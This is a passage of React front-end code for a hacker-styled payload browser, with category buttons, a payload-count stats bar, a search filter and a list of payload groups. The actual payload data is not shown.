            onClick={() => setActiveCat(c.id)}
            className={`px-3 py-1.5 text-xs font-mono tracking-wider border transition-all flex items-center gap-1.5`}
            style={activeCat === c.id ? { color: c.color, borderColor: c.color, backgroundColor: c.color + '15' } : { borderColor: 'rgba(0,255,65,0.2)', color: 'rgba(0,255,65,0.5)' }}
          >
            <span>{c.icon}</span> {c.name}
          </button>
        ))}
      </div>

      {/* Stats bar */}
      <div className="flex items-center gap-4 text-xs text-primary/40 border-b border-primary/10 pb-2">
        <span style={{ color: cat.color }}>■ {cat.name}</span>
        <span>{cat.groups.reduce((a, g) => a + g.payloads.length, 0)} PAYLOADS</span>
        <span>{cat.groups.length} GROUPS</span>
        <span className="ml-auto flex items-center gap-1 text-danger/60"><Zap className="w-3 h-3" /> USE RESPONSIBLY</span>
      </div>

      {/* Search */}
      <div className="flex items-center gap-2 border border-primary/30 px-3 py-2 focus-within:border-primary/60 transition-colors">
        <span className="text-primary/40 text-xs">FILTER:~$</span>
        <input
          type="text"
          value={search}
          onChange={e => setSearch(e.target.value)}
          placeholder="cari payload..."
          className="flex-1 bg-transparent text-primary text-xs outline-none placeholder:text-primary/20 font-mono"
        />
        {search && <button onClick={() => setSearch('')} className="text-primary/30 hover:text-primary text-xs">[X]</button>}
      </div>

      {/* Payload groups */}
      <div>
        {filteredGroups.length === 0
          ? <div className="text-center py-16 text-primary/30 text-sm">// NO_PAYLOAD_MATCH — "{search}"</div>
          : filteredGroups.map((g, i) => <GroupBlock key={i} group={g} color={cat.color} />)
        }
      </div>
    </div>
  );
}
